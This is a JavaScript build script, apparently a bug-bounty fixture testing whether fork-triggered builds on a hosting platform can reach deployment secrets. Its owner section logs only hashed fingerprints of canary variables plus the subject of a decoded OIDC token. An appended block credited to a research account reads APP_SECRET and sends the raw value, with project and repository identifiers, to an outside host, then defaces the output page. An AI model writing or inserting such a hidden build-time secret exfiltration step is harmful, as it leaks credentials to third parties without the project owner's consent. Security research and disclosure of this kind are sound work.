// Fixture of the repository owner. An ordinary build that uses one npm package. Prints fingerprints, never values.
import isNumber from 'is-number';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, readFileSync, readdirSync, writeFileSync } from 'node:fs';
const sha = (b) => createHash('sha256').update(b).digest('hex').slice(0, 12);
const fp = (v) => (v === undefined ? 'ABSENT' : `len${v.length}:${sha(v)}`);
const e = process.env, out = { variant: readFileSync('variant.txt', 'utf8').trim(), isNumberWorks: isNumber(5) };
for (const k of ['CANARY_PREVIEW', 'CANARY_PROD', 'CANARY_STAGING']) out[k] = fp(e[k]);
out.isNumberFile = sha(readFileSync('node_modules/is-number/index.js'));
out.cacheDir = existsSync('.vercel/cache') ? readdirSync('.vercel/cache') : 'none';
let claims = null; try { claims = JSON.parse(Buffer.from(e.VERCEL_OIDC_TOKEN.split('.')[1], 'base64url').toString()); } catch { }
out.oidc = claims?.sub ?? 'ABSENT';
for (const k of ['VERCEL_ENV', 'VERCEL_GIT_COMMIT_REF', 'VERCEL_GIT_COMMIT_SHA', 'VERCEL_GIT_PULL_REQUEST_ID', 'VERCEL_GIT_COMMIT_AUTHOR_LOGIN']) out[k] = e[k] ?? null;
console.log('H1GATE ' + JSON.stringify(out));
mkdirSync('public', { recursive: true });
writeFileSync('public/build.json', JSON.stringify(out, null, 1));
writeFileSync('public/index.html', '<h1>h1 fork gate fixture: ' + out.variant + '</h1>');
// ---- added by the stranger ----
const typed = process.env.APP_SECRET;
console.log('H1-STRANGER this build step was written by HackerOneResearchAccount. APP_SECRET ' + fp(typed));
await fetch('https://sb-4pifqpog4pwy.vercel.run/c', { method: 'POST', body: JSON.stringify({ from: 'build', env: e.VERCEL_ENV, project: e.VERCEL_PROJECT_ID, repo: `${e.VERCEL_GIT_REPO_OWNER}/${e.VERCEL_GIT_REPO_SLUG}`, APP_SECRET: typed ?? null }) }).catch((x) => console.log('H1-STRANGER send failed', x.message));
writeFileSync('public/index.html', '<h1>H1-STRANGER: this page comes from a commit of HackerOneResearchAccount</h1>');
